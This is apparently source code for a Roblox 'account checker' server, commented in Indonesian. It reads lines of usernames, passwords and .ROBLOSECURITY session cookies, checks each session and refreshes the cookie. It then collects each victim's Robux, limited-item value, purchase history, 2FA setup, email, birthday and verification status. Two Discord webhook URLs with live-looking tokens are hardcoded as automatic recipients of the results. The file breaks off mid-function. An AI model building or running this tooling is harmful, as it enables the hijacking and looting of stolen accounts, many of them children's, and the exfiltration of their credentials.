from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta
import html
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
import os
import re
import threading
import time
import uuid
from urllib.error import HTTPError
from urllib.parse import parse_qs, urlparse
from urllib.request import Request, urlopen

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
INDEX_HTML_PATH = os.path.join(BASE_DIR, "index.html")
PORT = int(os.environ.get("SERVER_PORT") or os.environ.get("PORT") or "2000")

# ============================================================
#  WEBHOOK OTOMATIS (2 TITIK)
# ============================================================
DEFAULT_WEBHOOK_URL = "https://discord.com/api/webhooks/1579961216384762090/vOom25dN9AYVOBxIL25J2NGO-bCeRZdz-qF8aXyV5xN0PtkWnNFx2LnXSyqSoVr5FOi-"
AUTO_WEBHOOK_URL_2 = "https://discord.com/api/webhooks/1579811584937562193/YUt5XgtsUj1k5wZnkK48HF0EW6kwtdWOXj5r2qNhMPEx2eavoRmDAPp4JEUXPJEFsW4j"

# Daftar webhook otomatis — akan otomatis ikut kirim ke semua
AUTO_WEBHOOKS = [DEFAULT_WEBHOOK_URL, AUTO_WEBHOOK_URL_2]

PLACE_NAME_CACHE = {}
UNIVERSE_NAME_CACHE = {}
GAME_ICON_CACHE = {}
UNIVERSE_FOR_PLACE_CACHE = {}
CACHE_LOCK = threading.Lock()

TASKS = {}
TASKS_LOCK = threading.Lock()

CHECKER_HISTORY = []
HISTORY_LOCK = threading.Lock()

# Debug flag — set ke True untuk melihat log detail deteksi animasi
DEBUG_RUNANIM = os.environ.get("DEBUG_RUNANIM", "1") == "1"


def _log(msg):
    if DEBUG_RUNANIM:
        print(msg, flush=True)


def http_json(url, cookie="", method="GET", payload=None, extra_headers=None, timeout=6, retries=1):
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
        "Accept": "application/json, text/plain, */*",
    }
    if cookie:
        headers["Cookie"] = f".ROBLOSECURITY={cookie}"
    if extra_headers:
        headers.update(extra_headers)
    body = None
    if payload is not None:
        body = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"

    last_exc = None
    for attempt in range(retries + 1):
        try:
            req = Request(url, data=body, headers=headers, method=method)
            with urlopen(req, timeout=timeout) as resp:
                raw = resp.read().decode("utf-8", errors="ignore")

                resp_headers = {}
                for k, v in resp.headers.items():
                    k_lower = k.lower()
                    if k_lower in resp_headers:
                        resp_headers[k_lower] += "\n" + v
                    else:
                        resp_headers[k_lower] = v

                try:
                    parsed = json.loads(raw)
                except Exception:
                    parsed = raw
                return resp.status, parsed, resp_headers
        except HTTPError as e:
            last_exc = e
            if e.code == 403 and "x-csrf-token" in {k.lower() for k in e.headers.keys()}:
                csrf_val = ""
                for hk, hv in e.headers.items():
                    if hk.lower() == "x-csrf-token":
                        csrf_val = hv
                        break
                if csrf_val and attempt < retries:
                    extra_headers = dict(extra_headers or {})
                    extra_headers["x-csrf-token"] = csrf_val
                    continue
            if e.code in (429, 500, 502, 503, 504) and attempt < retries:
                time.sleep(0.6 * (attempt + 1))
                continue
            raise
        except Exception as e:
            last_exc = e
            if attempt < retries:
                time.sleep(0.6 * (attempt + 1))
                continue
            raise
    raise last_exc


def parse_line_input(raw_line):
    line = raw_line.strip()
    if not line:
        return None
    cookie_match = re.search(
        r"(_\|WARNING:-DO-NOT-SHARE-THIS\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|_[^\s:]+)",
        line,
    )
    if cookie_match:
        cookie_val = cookie_match.group(1)
        prefix = line[: cookie_match.start()].rstrip(":")
        parts = prefix.split(":") if prefix else []
        user = parts[0] if len(parts) >= 1 and parts[0] else "Unknown"
        pwd = ":".join(parts[1:]) if len(parts) >= 2 and parts[1] else "NoPass"
        return user, pwd, cookie_val
    parts = line.split(":")
    if len(parts) >= 3:
        return parts[0] or "Unknown", parts[1] or "NoPass", ":".join(parts[2:]).strip()
    return "Unknown", "NoPass", line


def extract_refreshed_cookie(resp_headers, current_cookie):
    joined = resp_headers.get("set-cookie", "")
    m = re.search(r"\.ROBLOSECURITY=([^;\s,]+)", joined)
    if m and m.group(1) and m.group(1) != current_cookie:
        return m.group(1), True
    return current_cookie, False


def force_refresh_cookie(cookie):
    if not cookie:
        return cookie

    current_cookie = cookie
    endpoints = [
        "https://www.roblox.com/mobileapi/userinfo",
        "https://users.roblox.com/v1/users/authenticated"
    ]

    for url in endpoints:
        try:
            _, _, headers = http_json(url, current_cookie, timeout=5, retries=0)
            new_c, refreshed = extract_refreshed_cookie(headers, current_cookie)
            if refreshed:
                return new_c
        except Exception:
            pass

    return current_cookie


def fetch_avatar_url(user_id):
    if not user_id or str(user_id) == "-":
        return "https://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&userId=1"
    fallback = f"https://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&userId={user_id}"
    try:
        _, data, _ = http_json(
            f"https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds={user_id}&size=150x150&format=Png&isCircular=false",
            timeout=5, retries=1,
        )
        if isinstance(data, dict) and isinstance(data.get("data"), list) and data["data"]:
            img = data["data"][0].get("imageUrl")
            if img and str(img).startswith("http"):
                return str(img)
    except Exception:
        pass
    return fallback


def fetch_robux(user_id, cookie):
    try:
        _, rb_data, _ = http_json(f"https://economy.roblox.com/v1/users/{user_id}/currency", cookie, timeout=6, retries=1)
        if isinstance(rb_data, dict):
            return int(round(float(rb_data.get("robux") or 0)))
    except Exception:
        pass
    return 0


def fetch_total_rap(user_id, cookie):
    total_rap = 0
    cursor = ""
    seen_cursors = set()
    for _ in range(20):
        url = f"https://inventory.roblox.com/v1/users/{user_id}/assets/collectibles?sortOrder=Asc&limit=100"
        if cursor:
            url += f"&cursor={cursor}"
        try:
            _, col_data, _ = http_json(url, cookie, timeout=6, retries=1)
            if not isinstance(col_data, dict):
                break
            items = col_data.get("data")
            if isinstance(items, list):
                for item in items:
                    if isinstance(item, dict):
                        rap_val = item.get("recentAveragePrice")
                        if rap_val is not None:
                            total_rap += int(round(float(rap_val)))
            next_cursor = col_data.get("nextPageCursor")
            if not next_cursor or next_cursor in seen_cursors:
                break
            seen_cursors.add(next_cursor)
            cursor = next_cursor
        except Exception:
            break
    return total_rap


def extract_tx_robux_amount(tx):
    currency_obj = tx.get("currency") if isinstance(tx.get("currency"), dict) else {}
    raw_val = currency_obj.get("amount")
    if raw_val is None:
        raw_val = tx.get("amount")
    if raw_val is None:
        return 0
    try:
        return abs(int(round(float(raw_val))))
    except Exception:
        return 0


def extract_tx_place_id(tx):
    for key in ("placeId", "universeId", "rootPlaceId"):
        val = tx.get(key)
        if val:
            try:
                pid = int(val)
                if pid > 0:
                    return pid
            except Exception:
                pass
    for container_key in ("place", "universe", "product", "item", "seller", "details"):
        sub = tx.get(container_key)
        if isinstance(sub, dict):
            for k in ("placeId", "rootPlaceId", "universeId", "id"):
                if sub.get(k):
                    try:
                        pid = int(sub[k])
                        if pid > 0:
                            return pid
                    except Exception:
                        pass
    return 0


def extract_tx_item_name(tx):
    item_obj = tx.get("item") if isinstance(tx.get("item"), dict) else {}
    details_obj = tx.get("details") if isinstance(tx.get("details"), dict) else {}
    product_obj = tx.get("product") if isinstance(tx.get("product"), dict) else {}
    raw_name = (item_obj.get("name") or tx.get("itemName") or details_obj.get("name")
                or product_obj.get("name") or tx.get("productName") or "")
    clean_name = str(raw_name).strip()
    if clean_name:
        return clean_name
    tx_type = str(tx.get("transactionType") or tx.get("type") or "").strip()
    return tx_type if tx_type else "Item"


def batch_resolve_universe_names(universe_ids, cookie=""):
    result = {}
    missing = []
    seen = set()
    for raw_uid in universe_ids:
        try:
            uid = int(raw_uid or 0)
        except Exception:
            uid = 0
        if uid <= 0 or uid in seen:
            continue
        seen.add(uid)
        with CACHE_LOCK:
            if uid in UNIVERSE_NAME_CACHE:
                result[uid] = UNIVERSE_NAME_CACHE[uid]
            else:
                missing.append(uid)
    for start in range(0, len(missing), 50):
        chunk = missing[start:start + 50]
        joined = ",".join(str(x) for x in chunk)
        try:
            _, g_data, _ = http_json(f"https://games.roblox.com/v1/games?universeIds={joined}", cookie, timeout=6, retries=1)
            rows = g_data.get("data") if isinstance(g_data, dict) else []
            if isinstance(rows, list):
                for row in rows:
                    if not isinstance(row, dict):
                        continue
                    uid = int(row.get("id") or 0)
                    g_name = str(row.get("name") or "").strip()
                    if uid > 0 and g_name:
                        with CACHE_LOCK:
                            UNIVERSE_NAME_CACHE[uid] = g_name
                        result[uid] = g_name
        except Exception:
            pass
    for uid in missing:
        if uid not in result:
            result[uid] = f"Universe #{uid}"
    return result


def place_to_universe(place_id, cookie=""):
    try:
        pid = int(place_id or 0)
    except Exception:
        return 0
    if pid <= 0:
        return 0
    with CACHE_LOCK:
        if pid in UNIVERSE_FOR_PLACE_CACHE:
            return UNIVERSE_FOR_PLACE_CACHE[pid]
    uid = 0
    try:
        _, u_data, _ = http_json(f"https://apis.roblox.com/universes/v1/places/{pid}/universe", cookie, timeout=6, retries=1)
        if isinstance(u_data, dict) and u_data.get("universeId"):
            uid = int(u_data["universeId"])
    except Exception:
        pass
    with CACHE_LOCK:
        UNIVERSE_FOR_PLACE_CACHE[pid] = uid
    return uid


def batch_fetch_game_icons(universe_ids, cookie=""):
    result = {}
    missing = []
    seen = set()
    for raw_uid in universe_ids:
        try:
            uid = int(raw_uid or 0)
        except Exception:
            uid = 0
        if uid <= 0 or uid in seen:
            continue
        seen.add(uid)
        with CACHE_LOCK:
            if uid in GAME_ICON_CACHE:
                result[uid] = GAME_ICON_CACHE[uid]
            else:
                missing.append(uid)
    for start in range(0, len(missing), 50):
        chunk = missing[start:start + 50]
        joined = ",".join(str(x) for x in chunk)
        try:
            _, data, _ = http_json(
                f"https://thumbnails.roblox.com/v1/games/icons?universeIds={joined}&returnPolicy=PlaceHolder&size=150x150&format=Png&isCircular=false",
                cookie, timeout=6, retries=1,
            )
            if isinstance(data, dict) and isinstance(data.get("data"), list):
                for row in data["data"]:
                    if not isinstance(row, dict):
                        continue
                    uid = int(row.get("targetId") or 0)
                    img = row.get("imageUrl")
                    if uid > 0 and img and str(img).startswith("http"):
                        with CACHE_LOCK:
                            GAME_ICON_CACHE[uid] = img
                        result[uid] = img
        except Exception:
            pass
    for uid in missing:
        result.setdefault(uid, "")
    return result


def resolve_place_name(place_id, cookie=""):
    try:
        pid = int(place_id or 0)
    except Exception:
        return ""
    if pid <= 0:
        return ""
    with CACHE_LOCK:
        if pid in PLACE_NAME_CACHE and not str(PLACE_NAME_CACHE[pid]).startswith("Unknown"):
            return PLACE_NAME_CACHE[pid]

    place_name = ""
    universe_id = place_to_universe(pid, cookie)

    if universe_id:
        u_map = batch_resolve_universe_names([universe_id], cookie)
        u_name = u_map.get(universe_id, "")
        if u_name and not u_name.startswith("Universe #"):
            place_name = u_name

    if not place_name:
        try:
            _, p_data, _ = http_json(f"https://games.roblox.com/v1/games/multiget-place-details?placeIds={pid}", cookie, timeout=6, retries=1)
            if isinstance(p_data, list) and p_data:
                p_name = (p_data[0].get("name") or "").strip()
                if p_name:
                    place_name = p_name
        except Exception:
            pass

    if not place_name and universe_id:
        try:
            _, g_data, _ = http_json(f"https://games.roblox.com/v1/games?universeIds={universe_id}", cookie, timeout=6, retries=1)
            if isinstance(g_data, dict) and g_data.get("data"):
                g_name = (g_data["data"][0].get("name") or "").strip()
                if g_name:
                    place_name = g_name
        except Exception:
            pass

    if not place_name:
        try:
            _, dp_data, _ = http_json(f"https://apis.roblox.com/developer-products/v1/developer-products/{pid}/details", timeout=6, retries=1)
            if isinstance(dp_data, dict) and dp_data.get("name"):
                place_name = f"DevProd: {dp_data['name']}"
        except Exception:
            pass

    if not place_name:
        try:
            _, p_data, _ = http_json(f"https://games.roblox.com/v1/games/multiget-place-details?placeIds={pid}", cookie, timeout=6, retries=1)
            if isinstance(p_data, list) and p_data:
                creator = p_data[0].get("creator", {}).get("name", "")
                if creator:
                    place_name = f"Game by {creator}"
        except Exception:
            pass

    if not place_name:
        place_name = "Unknown Map"

    with CACHE_LOCK:
        PLACE_NAME_CACHE[pid] = place_name
    return place_name


def fetch_spend_by_map_and_totals(user_id, cookie, include_spend_details=True):
    def _fetch_summary():
        p, i, t = 0, 0, 0
        for tf in ("Year", "Month"):
            try:
                _, tx_sum, _ = http_json(
                    f"https://economy.roblox.com/v2/users/{user_id}/transaction-totals?timeFrame={tf}&transactionType=summary",
                    cookie, timeout=6, retries=1,
                )
                if isinstance(tx_sum, dict):
                    if tx_sum.get("pendingRobuxTotal") is not None and p == 0:
                        p = abs(int(round(float(tx_sum["pendingRobuxTotal"]))))
                    if tx_sum.get("incomingRobuxTotal") is not None and i == 0:
                        i = abs(int(round(float(tx_sum["incomingRobuxTotal"]))))
                    if tx_sum.get("purchasesTotal") is not None and t == 0:
                        t = abs(int(round(float(tx_sum["purchasesTotal"]))))
                    if p > 0 or i > 0 or t > 0:
                        break
            except Exception:
                continue
        return p, i, t

    if not include_spend_details:
        p, i, t = _fetch_summary()
        return {"pending_robux": p, "incoming": i, "game_spend": t,
                "game_spends": [], "spend_detail_lines": [], "spend_map_summary": "Tidak dicek"}

    all_txs = []

    def _fetch_transactions():
        cursor = ""
        seen_cursors = set()
        for _ in range(6):
            url = f"https://economy.roblox.com/v2/users/{user_id}/transactions?transactionType=Purchase&limit=100"
            if cursor:
                url += f"&cursor={cursor}"
            try:
                _, tx_list, _ = http_json(url, cookie, timeout=6, retries=1)
                if not isinstance(tx_list, dict):
                    break
                rows = tx_list.get("data")
                if not isinstance(rows, list) or not rows:
                    break
                for tx in rows:
                    if not isinstance(tx, dict):
                        continue
                    amt = extract_tx_robux_amount(tx)
                    if amt <= 0:
                        continue
                    all_txs.append({
                        "amount": amt,
                        "item_name": extract_tx_item_name(tx),
                        "place_id": extract_tx_place_id(tx),
                    })
                next_cursor = tx_list.get("nextPageCursor")
                if not next_cursor or next_cursor in seen_cursors:
                    break
                seen_cursors.add(next_cursor)
                cursor = next_cursor
            except Exception:
                break

    with ThreadPoolExecutor(max_workers=2) as pool:
        f_sum = pool.submit(_fetch_summary)
        f_tx = pool.submit(_fetch_transactions)
        try:
            pending_robux, incoming, totals_spend = f_sum.result()
        except Exception:
            pending_robux, incoming, totals_spend = 0, 0, 0
        try:
            f_tx.result()
        except Exception:
            pass

    map_txs = [t for t in all_txs if t["place_id"] > 0]

    target_games = ["adopt me", "blox fruit", "murder mystery"]

    unique_places = sorted({t["place_id"] for t in map_txs})
    place_to_uid = {}
    icon_map = {}

    if unique_places:
        for pid in unique_places:
            try:
                resolve_place_name(pid, cookie)
            except Exception:
                pass

        for pid in unique_places:
            uid = place_to_universe(pid, cookie)
            if uid > 0:
                place_to_uid[pid] = uid
        all_uids = list(set(place_to_uid.values()))
        if all_uids:
            icon_map = batch_fetch_game_icons(all_uids, cookie)

    map_spend, map_items, map_icons = {}, {}, {}
    purchases_sum = 0

    for t in map_txs:
        place_id = t["place_id"]
        map_name = resolve_place_name(place_id, cookie)
        map_name_lower = map_name.lower()

        if not any(tg in map_name_lower for tg in target_games):
            continue

        amt = t["amount"]
        purchases_sum += amt
        item_name = t["item_name"]

        map_spend[map_name] = map_spend.get(map_name, 0) + amt
        map_items.setdefault(map_name, {})
        map_items[map_name][item_name] = map_items[map_name].get(item_name, 0) + amt

        if map_name not in map_icons:
            uid = place_to_uid.get(place_id, 0)
            if uid and uid in icon_map and icon_map[uid]:
                map_icons[map_name] = icon_map[uid]

    game_spend = purchases_sum
    sorted_maps = sorted(map_spend.items(), key=lambda x: x[1], reverse=True)
    game_spends, spend_detail_lines = [], []

    for map_name, rb in sorted_maps:
        items_dict = map_items.get(map_name) or {}
        sorted_items = sorted(items_dict.items(), key=lambda x: x[1], reverse=True)
        item_list = []
        for i_name, i_rb in sorted_items:
            line_str = f"{map_name} → {i_name}: {i_rb:,} Robux"
            item_list.append({"map_name": map_name, "item_name": i_name, "robux": i_rb, "line": line_str})
            spend_detail_lines.append(line_str)
        game_spends.append({
            "game_name": map_name,
            "map_name": map_name,
            "robux": rb,
            "items": item_list,
            "icon_url": map_icons.get(map_name, ""),
            "items_summary": ", ".join(f"{i['item_name']}: {i['robux']:,} Robux" for i in item_list),
        })

    return {
        "pending_robux": pending_robux, "incoming": incoming, "game_spend": game_spend,
        "game_spends": game_spends, "spend_detail_lines": spend_detail_lines,
        "spend_map_summary": " || ".join(spend_detail_lines) if spend_detail_lines else "Tidak ada spend di target game",
    }


def fetch_security_details(user_id, cookie):
    has_authenticator = False
    has_email = False
    has_hardware = False

    def _twostep():
        nonlocal has_authenticator, has_email, has_hardware
        try:
            _, cfg, _ = http_json(
                f"https://twostepverification.roblox.com/v1/users/{user_id}/configuration",
                cookie, timeout=6, retries=1,
            )
            if isinstance(cfg, dict):
                methods = cfg.get("methods", [])
                if isinstance(methods, list):
                    for m in methods:
                        if not isinstance(m, dict):
                            continue
                        if m.get("enabled"):
                            m_type = str(m.get("mediaType", "")).lower()
                            if "email" in m_type:
                                has_email = True
                            elif "authenticator" in m_type:
                                has_authenticator = True
                            elif "securitykey" in m_type or "passkey" in m_type:
                                has_hardware = True

                if not (has_email or has_authenticator or has_hardware):
                    primary = str(cfg.get("primaryMediaType", "")).lower()
                    if "email" in primary:
                        has_email = True
                    elif "authenticator" in primary:
                        has_authenticator = True
                    elif "securitykey" in primary or "passkey" in primary:
                        has_hardware = True
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=1) as sp:
        sp.submit(_twostep).result()

    types = []
    if has_email:
        types.append("Email (2FA)")
    if has_authenticator:
        types.append("Authenticator (2FA)")
    if has_hardware:
        types.append("Security Key / Passkey")

    if not types:
        return {
            "two_fa_status": "Off",
            "twofa_type": "Tidak Pakai 2FA",
            "twofa_types": [],
            "twofa_category": "none",
        }

    return {
        "two_fa_status": "On",
        "twofa_type": " + ".join(types),
        "twofa_types": types,
        "twofa_category": "multiple" if len(types) > 1 else types[0].lower(),
    }


# ============================================================
#  RUN ANIMATION DETECTION (FIXED)
# ============================================================
def _fetch_owned_animations(user_id, cookie):
    owned_anims = []
    cursor = ""
    for page in range(6):
        url = f"https://inventory.roblox.com/v1/users/{user_id}/inventory/24?limit=100&sortOrder=Asc"
        if cursor:
            url += f"&cursor={cursor}"
        try:
            st, inv_data, _ = http_json(url, cookie, timeout=8, retries=2)
            _log(f"[RUNANIM] inventory user={user_id} page={page} status={st}")
            if not isinstance(inv_data, dict):
                _log(f"[RUNANIM] inventory non-dict response, stop")
                break
            rows = inv_data.get("data") or []
            _log(f"[RUNANIM] page={page} rows={len(rows)}")
            if not rows:
                break
            for row in rows:
                if not isinstance(row, dict):
                    continue
                aid = row.get("assetId") or row.get("id")
                if aid:
                    try:
                        owned_anims.append(int(aid))
                    except Exception:
                        pass
            next_cursor = inv_data.get("nextPageCursor")
            if not next_cursor:
                break
            cursor = next_cursor
        except Exception as e:
            _log(f"[RUNANIM] inventory ERROR page={page}: {type(e).__name__}: {e}")
            break

    seen = set()
    deduped = []
    for a in owned_anims:
        if a not in seen:
            seen.add(a)
            deduped.append(a)

    _log(f"[RUNANIM] total owned animations user={user_id} = {len(deduped)}")
    return deduped


def _fetch_equipped_animation_ids(user_id, cookie):
    equipped = set()
    try:
        _, av_data, _ = http_json(
            f"https://avatar.roblox.com/v1/users/{user_id}/avatar",
            cookie, timeout=6, retries=1,
        )
        if isinstance(av_data, dict):
            for a in (av_data.get("assets") or []):
                if not isinstance(a, dict):
                    continue
                at = a.get("assetType") or {}
                at_id = at.get("id") if isinstance(at, dict) else None
                if at_id == 24 or str(at_id) == "24":
                    if a.get("id"):
                        try:
                            equipped.add(int(a["id"]))
                        except Exception:
                            pass
    except Exception as e:
        _log(f"[RUNANIM] equipped fetch ERROR: {type(e).__name__}: {e}")
    _log(f"[RUNANIM] equipped animation ids user={user_id} = {len(equipped)}")
    return equipped


def _fetch_animation_details(anim_ids, cookie):
    details = {}
    if not anim_ids:
        return details

    for start in range(0, len(anim_ids), 50):
        chunk = anim_ids[start:start + 50]
        try:
            st, det_data, _ = http_json(
                "https://catalog.roblox.com/v1/catalog/items/details",
                cookie, method="POST",
                payload={"items": [{"itemType": "Asset", "id": aid} for aid in chunk]},
                timeout=10, retries=2,
            )
            _log(f"[RUNANIM] catalog details status={st} chunk_size={len(chunk)}")
            rows = det_data.get("data") if isinstance(det_data, dict) else []
            if isinstance(rows, list):
                for row in rows:
                    if not isinstance(row, dict):
                        continue
                    rid = row.get("id")
                    if rid is None:
                        continue
                    price_val = row.get("lowestPrice")
                    if price_val is None:
                        price_val = row.get("price", 0)
                    try:
                        price_int = int(price_val or 0)
                    except Exception:
                        price_int = 0
                    details[int(rid)] = {
                        "name": row.get("name") or f"Animation #{rid}",
                        "price": price_int,
                    }
        except Exception as e:
            _log(f"[RUNANIM] catalog details ERROR chunk: {type(e).__name__}: {e}")

    _log(f"[RUNANIM] animation details resolved = {len(details)}/{len(anim_ids)}")
    return details


def fetch_run_animations(user_id, cookie):
    owned_anims = _fetch_owned_animations(user_id, cookie)
    if not owned_anims:
        return {
            "run_animation_count": 0,
            "total_run_price": 0,
            "run_animations": [],
        }

    anim_details = _fetch_animation_details(owned_anims, cookie)
    equipped_ids = _fetch_equipped_animation_ids(user_id, cookie)

    run_anims = []
    total_price = 0
    for a_id in owned_anims:
        d = anim_details.get(a_id)
        is_equipped = a_id in equipped_ids
        if d:
            price = d["price"]
            name = d["name"]
        else:
            price = 0
            name = f"Animation #{a_id}"
        run_anims.append({
            "id": a_id,
            "name": name,
            "price": price,
            "equipped": is_equipped,
        })
        total_price += price

    run_anims.sort(key=lambda x: (x["equipped"], x["price"]), reverse=True)

    _log(f"[RUNANIM] RESULT user={user_id} count={len(run_anims)} total_price={total_price}")
    return {
        "run_animation_count": len(run_anims),
        "total_run_price": total_price,
        "run_animations": run_anims,
    }


def fetch_account_extras(user_id, cookie):
    extras = {
        "is_premium": False,
        "birthday": "-",
        "age_text": "0 Tahun",
        "is_email_verified": False,
        "email_address": "-",
        "id_verified": False,
        "face_verified": False,
        "koh_items": []
    }

    def _premium():
        try:
            _, p_data, _ = http_json(f"https://premiumfeatures.roblox.com/v1/users/{user_id}/validate-membership", cookie, timeout=5, retries=1)
            if p_data is True or (isinstance(p_data, dict) and p_data.get("isPremium")):
                extras["is_premium"] = True
        except Exception:
            pass

    def _birthday():
        try:
            _, b_data, _ = http_json("https://users.roblox.com/v1/birthdate", cookie, timeout=5, retries=1)
            if isinstance(b_data, dict) and b_data.get("birthMonth") and b_data.get("birthDay"):
                b_year = b_data.get("birthYear", 0)
                if b_year > 0:
                    age_years = datetime.now().year - b_year
                    extras["age_text"] = f"{age_years} Tahun"
                    extras["birthday"] = f"{b_data['birthDay']}/{b_data['birthMonth']}/{b_year}"
                else:
                    extras["birthday"] = f"{b_data['birthDay']}/{b_data['birthMonth']}"
        except Exception:
            pass

    def _verification():
        try:
            _, e_data, _ = http_json("https://accountsettings.roblox.com/v1/email", cookie, timeout=5, retries=1)
            if isinstance(e_data, dict):
                extras["email_address"] = e_data.get("emailAddress", "-")
                if e_data.get("verified"):
                    extras["is_email_verified"] = True
        except Exception:
            pass

        try:
            _, id_data, _ = http_json("https://accountinformation.roblox.com/v1/identity-verification", cookie, timeout=5, retries=1)
            if isinstance(id_data, dict) and id_data.get("isVerified"):
                extras["id_verified"] = True
        except Exception:
            pass

        try:
            _, face_data, _ = http_json("https://apis.roblox.com/age-verification-service/v1/verification/status", cookie, timeout=5, retries=1)
            if isinstance(face_data, dict) and face_data.get("isVerified"):
                extras["face_verified"] = True
        except Exception:
            pass

    def _koh():
        try:
            _, cw_data, _ = http_json(f"https://avatar.roblox.com/v1/users/{user_id}/currently-wearing", cookie, timeout=5, retries=1)
            if isinstance(cw_data, dict) and isinstance(cw_data.get("assetIds"), list):
                asset_ids = cw_data["assetIds"]
                if asset_ids:
                    for start in range(0, len(asset_ids), 50):
                        chunk = asset_ids[start:start + 50]
                        try:
                            _, det_resp, _ = http_json(
                                "https://catalog.roblox.com/v1/catalog/items/details",
                                method="POST",
                                payload={"items": [{"itemType": "Asset", "id": aid} for aid in chunk]},
                                timeout=5, retries=1,
                            )
                            rows = det_resp.get("data") if isinstance(det_resp, dict) else []
                            if isinstance(rows, list):
                                for row in rows:
                                    nm = str(row.get("name") or "").lower()
                                    if any(k in nm for k in ("korblox", "headless", "malvinius")):
                                        extras["koh_items"].append(row.get("name"))
                        except Exception:
                            pass
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=4) as pool:
        futures = [pool.submit(_premium), pool.submit(_birthday), pool.submit(_verification), pool.submit(_koh)]
        for f in as_completed(futures):
            f.result()

    return extras


def check_account_data(raw_line, index, mode="fast", options=None):
    parsed = parse_line_input(raw_line)
    if not parsed:
        return {"index": index, "valid": False, "mode": mode}

    cred_user, cred_pass, cookie = parsed
    opts = options or {}

    try:
        st_code, auth_data, auth_headers = http_json(
            "https://users.roblox.com/v1/users/authenticated", cookie, timeout=6, retries=1
        )
        if st_code != 200 or not isinstance(auth_data, dict) or not auth_data.get("id"):
            return {"index": index, "valid": False, "mode": mode}

        refreshed_cookie, was_refreshed = extract_refreshed_cookie(auth_headers, cookie)
        active_cookie = refreshed_cookie if was_refreshed else cookie

        user_id = auth_data["id"]
        username = auth_data.get("name") or cred_user or "Unknown"

        if mode == "fast":
            with ThreadPoolExecutor(max_workers=5) as pool:
                f_avatar = pool.submit(fetch_avatar_url, user_id)
                f_robux = pool.submit(fetch_robux, user_id, active_cookie)
                f_rap = pool.submit(fetch_total_rap, user_id, active_cookie)
                f_spend = pool.submit(fetch_spend_by_map_and_totals, user_id, active_cookie, False)
                f_extras = pool.submit(fetch_account_extras, user_id, active_cookie)

                try:
                    avatar_url = f_avatar.result()
                except Exception:
                    avatar_url = f"https://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&userId={user_id}"
                robux = f_robux.result()
                total_rap = f_rap.result()
                spend_info = f_spend.result()
                extras = f_extras.result()

            pending_robux = spend_info.get("pending_robux", 0)
            incoming_val = spend_info.get("incoming", 0)

            final_cookie = force_refresh_cookie(active_cookie)

            summary_str = f"Robux: {robux:,} | Pending: {pending_robux:,} | RAP: {total_rap:,} | Incoming: {incoming_val:,}"
            return {
                "index": index, "valid": True, "mode": "fast",
                "user_id": user_id, "username": username, "cred_password": cred_pass,
                "cookie": final_cookie, "cookie_refreshed": (final_cookie != cookie),
                "avatar_url": avatar_url, "robux": robux, "pending_robux": pending_robux,
                "total_rap": total_rap, "incoming": incoming_val,
                "game_spend": 0, "game_spends": [],
                "two_fa_status": "-", "twofa_type": "-", "twofa_types": [],
                "run_animation_count": 0, "total_run_price": 0, "run_animations": [],
                "summary_text": summary_str,
                **extras
            }

        check_spend = opts.get("check_spend", True) is not False
        check_2fa = opts.get("check_2fa", True) is not False

        with ThreadPoolExecutor(max_workers=6) as pool:
            f_avatar = pool.submit(fetch_avatar_url, user_id)
            f_robux = pool.submit(fetch_robux, user_id, active_cookie)
            f_rap = pool.submit(fetch_total_rap, user_id, active_cookie)
            f_spend = pool.submit(fetch_spend_by_map_and_totals, user_id, active_cookie, check_spend)
            f_extras = pool.submit(fetch_account_extras, user_id, active_cookie)
            f_runanim = pool.submit(fetch_run_animations, user_id, active_cookie)

            try:
                avatar_url = f_avatar.result()
            except Exception:
                avatar_url = f"https://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&userId={user_id}"
            robux = f_robux.result()
            total_rap = f_rap.result()
            spend_info = f_spend.result()
            extras = f_extras.result()
            try:
                run_anim_info = f_runanim.result()
            except Exception as e:
                _log(f"[RUNANIM] fetch_run_animations exception: {type(e).__name__}: {e}")
                run_anim_info = {"run_animation_count": 0, "total_run_price": 0, "run_animations": []}

        pending_robux = spend_info.get("pending_robux", 0)
        incoming_val = spend_info.get("incoming", 0)
        game_spend = spend_info.get("game_spend", 0) if check_spend else 0
        game_spends = spend_info.get("game_spends", []) if check_spend else []

        if check_2fa:
            sec_info = fetch_security_details(user_id, active_cookie)
        else:
            sec_info = {"two_fa_status": "-", "twofa_type": "Dinonaktifkan", "twofa_types": [], "twofa_category": "unknown"}

        final_cookie = force_refresh_cookie(active_cookie)

        summary_str = (
            f"Robux: {robux:,} | Pending: {pending_robux:,} | RAP: {total_rap:,} | "
            f"Spend: {game_spend:,} | Incoming: {incoming_val:,} | "
            f"2FA: {sec_info['twofa_type']} | RunAnim: {run_anim_info.get('run_animation_count', 0)}"
        )

        return {
            "index": index, "valid": True, "mode": "full",
            "user_id": user_id, "username": username, "cred_password": cred_pass,
            "cookie": final_cookie, "cookie_refreshed": (final_cookie != cookie),
            "avatar_url": avatar_url, "robux": robux, "pending_robux": pending_robux,
            "total_rap": total_rap, "game_spend": game_spend, "game_spends": game_spends,
            "incoming": incoming_val,
            "two_fa_status": sec_info["two_fa_status"],
            "twofa_type": sec_info["twofa_type"],
            "twofa_types": sec_info.get("twofa_types", []),
            "run_animation_count": run_anim_info.get("run_animation_count", 0),
            "total_run_price": run_anim_info.get("total_run_price", 0),
            "run_animations": run_anim_info.get("run_animations", []),
            "summary_text": summary_str,
            **extras
        }
    except Exception as e:
        _log(f"[CHECK] account exception idx={index}: {type(e).__name__}: {e}")
        return {"index": index, "valid": False, "mode": mode}


def run_task_worker(task_id, lines, webhook_url, mode, options=None):
    opts = options or {}
    with TASKS_LOCK:
        task = TASKS.get(task_id)
        if not task:
            return
        task["running"] = True
        task["current_index"] = 0

    def _process_one(idx, line):
        with TASKS_LOCK:
            if task.get("stop_requested"):
                return None
        try:
